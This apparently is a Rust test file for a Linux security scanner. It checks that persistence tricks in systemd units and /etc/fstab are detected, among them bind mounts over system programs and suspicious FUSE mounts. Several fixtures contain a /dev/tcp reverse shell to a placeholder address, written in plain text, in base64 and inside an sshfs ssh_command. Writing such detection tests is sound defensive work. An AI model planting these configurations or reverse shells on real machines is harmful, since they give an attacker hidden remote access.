//! Unit files that change what a service runs without an `Exec` line are judged as drop-ins are
//! (`PERS-SYSTEMD-LOCAL`, `PERS-SYSTEMD-USER`), and the mounts made at boot (`/etc/fstab`, local
//! `.mount` units): a bind over a system folder (`PERS-MOUNT-BIND`), a FUSE mount whose program is
//! suspicious (`PERS-MOUNT-FUSE`). Made-up files in a temporary folder.

use scanner::baseline::newly_tracked_since;
use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

/// A computer with dpkg.
fn computer(root: &Path) {
    write(root, "/var/lib/dpkg/info/base.list", "/usr/bin/sshfs\n");
    write(
        root,
        "/var/lib/dpkg/status",
        "Package: base\nStatus: install ok installed\nVersion: 1\nArchitecture: amd64\n\n",
    );
    write(root, "/usr/bin/sshfs", "\x7fELF");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn level(report: &Report, rule: &str) -> Option<Severity> {
    report.findings.iter().filter(|f| f.rule == rule).map(|f| f.severity).max()
}

fn rules(report: &Report, prefix: &str) -> Vec<String> {
    report
        .findings
        .iter()
        .filter(|f| f.rule.starts_with(prefix))
        .map(|f| format!("{} {:?} {} {}", f.rule, f.severity, f.title, f.evidence))
        .collect()
}

const UNIT: &str = "/etc/systemd/system/backup.service";

fn unit_with(setting: &str) -> Report {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    write(root, UNIT, &format!("[Service]\nType=oneshot\nExecStart=/usr/bin/true\n{setting}\n"));
    scan(root)
}

#[test]
fn a_unit_file_that_changes_what_runs_without_an_exec_line_is_medium() {
    for setting in [
        "RootDirectory=/srv/other",
        "RootImage=/srv/other.raw",
        "BindPaths=/srv/a:/srv/b",
        "ExtensionDirectories=/srv/ext",
        "ExecSearchPath=/srv/bin",
        "PAMName=other",
        "StandardInput=file:/srv/input",
        "StandardInputText=echo hello",
    ] {
        assert_eq!(level(&unit_with(setting), "PERS-SYSTEMD-LOCAL"), Some(Severity::Medium), "{setting}");
    }
    // a plain local unit stays Low
    assert_eq!(level(&unit_with(""), "PERS-SYSTEMD-LOCAL"), Some(Severity::Low));
}

#[test]
fn a_unit_file_that_lays_a_file_over_a_system_program_is_high_also_when_its_name_is_allowed() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    write(root, UNIT, "[Service]\nExecStart=/usr/bin/true\nBindReadOnlyPaths=/srv/fake:/usr/sbin/sshd\n");
    let mut cfg = Config::default();
    cfg.allowed_systemd_units.push("backup.service".into());
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &cfg, &opts, &|_| {});
    assert_eq!(level(&report, "PERS-SYSTEMD-LOCAL"), Some(Severity::High));
    let f = report.findings.iter().find(|f| f.rule == "PERS-SYSTEMD-LOCAL").expect("finding");
    assert!(f.evidence.contains("/usr/sbin/sshd"), "{}", f.evidence);
}

#[test]
fn a_root_folder_others_can_change_is_high() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    write(root, UNIT, "[Service]\nExecStart=/usr/bin/true\nRootDirectory=/srv/open\n");
    fs::create_dir_all(root.join("srv/open")).expect("mkdir");
    fs::set_permissions(root.join("srv/open"), fs::Permissions::from_mode(0o777)).expect("chmod");
    assert_eq!(level(&scan(root), "PERS-SYSTEMD-LOCAL"), Some(Severity::High));
}

#[test]
fn a_reverse_shell_fed_to_a_units_input_is_found() {
    for setting in [
        "StandardInputText=bash -i >& /dev/tcp/203.0.113.9/4444 0>&1".to_string(),
        // the same, in base64
        "StandardInputData=YmFzaCAtaSA+JiAvZGV2L3RjcC8yMDMuMC4xMTMuOS80NDQ0IDA+JjEK".to_string(),
    ] {
        let report = unit_with(&format!("StandardInput=data\n{setting}"));
        let worst = level(&report, "PERS-SYSTEMD-EXEC");
        assert!(worst.is_some_and(|s| s >= Severity::High), "{setting}: {:?}", rules(&report, "PERS-"));
    }
}

#[test]
fn a_user_unit_that_lays_a_file_over_a_system_program_is_high() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    write(root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
    write(
        root,
        "/home/anna/.config/systemd/user/x.service",
        "[Service]\nExecStart=/usr/bin/true\nBindPaths=/home/anna/x:/usr/bin/ls\n",
    );
    assert_eq!(level(&scan(root), "PERS-SYSTEMD-USER"), Some(Severity::High));
}

#[test]
fn a_bind_over_a_system_folder_in_fstab_or_a_mount_unit_is_high() {
    for (path, text) in [
        ("/etc/fstab", "/opt/.cache/bin /usr/bin none bind 0 0\n"),
        ("/etc/fstab", "/srv/etc /etc none rbind,ro 0 0\n"),
        ("/etc/fstab", "overlay /usr overlay lowerdir=/usr,upperdir=/opt/u,workdir=/opt/w 0 0\n"),
        ("/etc/systemd/system/usr-sbin.mount", "[Mount]\nWhat=/opt/x\nWhere=/usr/sbin\nType=none\nOptions=bind\n"),
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        computer(root);
        write(root, path, text);
        let report = scan(root);
        assert_eq!(level(&report, "PERS-MOUNT-BIND"), Some(Severity::High), "{text}");
        let f = report.findings.iter().find(|f| f.rule == "PERS-MOUNT-BIND").expect("finding");
        assert_eq!(f.path.as_deref(), Some(path));
    }
}

#[test]
fn a_fuse_mount_whose_program_is_suspicious_is_reported() {
    for text in ["/dev/shm/.x#data /mnt/d fuse defaults 0 0\n", "data /mnt/d fuse./tmp/.x defaults 0 0\n"] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        computer(root);
        write(root, "/etc/fstab", text);
        let report = scan(root);
        assert!(
            level(&report, "PERS-MOUNT-FUSE").is_some_and(|s| s >= Severity::Medium),
            "{text}: {:?}",
            rules(&report, "PERS-")
        );
    }
}

#[test]
fn a_normal_fstab_is_quiet_and_kept_in_the_baseline() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    write(
        root,
        "/etc/fstab",
        "# /etc/fstab: static file system information.\n\
         UUID=1111-2222 / btrfs defaults,subvol=@rootfs 0 0\n\
         UUID=1111-2222 /home btrfs defaults,subvol=@home 0 0\n\
         UUID=1111-2222 /.snapshots btrfs subvol=@snapshots 0 0\n\
         UUID=3333 /boot/efi vfat umask=0077 0 1\n\
         UUID=4444 none swap sw 0 0\n\
         nas:/export/media /mnt/media nfs4 defaults,_netdev 0 0\n\
         anna@nas:/home /mnt/nas fuse.sshfs defaults,_netdev,IdentityFile=/home/anna/.ssh/id_ed25519,allow_other 0 0\n\
         sshfs#anna@nas:/srv /mnt/srv fuse defaults,_netdev 0 0\n\
         /dev/sdb1 /mnt/windows ntfs-3g defaults,uid=1000 0 0\n\
         /dev/sdc1 /usr ext4 defaults 0 2\n\
         /usr /usr none bind,ro 0 0\n\
         /srv/www /var/www none bind 0 0\n\
         tmpfs /tmp tmpfs defaults,noatime 0 0\n\
         /dev/sr0 /media/cdrom0 udf,iso9660 user,noauto 0 0\n",
    );
    let report = scan(root);
    let mounts = rules(&report, "PERS-MOUNT-");
    assert!(mounts.is_empty(), "{mounts:?}");
    assert!(report.inventory.persistence_files.contains_key("/etc/fstab"), "not recorded");
    assert_eq!(newly_tracked_since("/etc/fstab"), Some("0.40.77"));
}

#[test]
fn an_sshfs_mount_that_runs_another_program_in_place_of_ssh_is_reported() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    write(
        root,
        "/etc/fstab",
        "u@nas:/ /mnt/n fuse.sshfs ssh_command=bash\\040-i\\040>&\\040/dev/tcp/203.0.113.9/4444\\0400>&1,_netdev 0 0\n",
    );
    let report = scan(root);
    assert!(level(&report, "PERS-MOUNT-FUSE").is_some_and(|s| s >= Severity::High), "{:?}", rules(&report, "PERS-"));
}

#[test]
fn a_mount_unit_of_a_package_is_not_judged() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    let path = "/etc/systemd/system/usr-sbin.mount";
    write(root, path, "[Mount]\nWhat=/opt/x\nWhere=/usr/sbin\nOptions=bind\n");
    write(root, "/var/lib/dpkg/info/base.list", &format!("/usr/bin/sshfs\n{path}\n"));
    assert!(rules(&scan(root), "PERS-MOUNT-").is_empty());
}
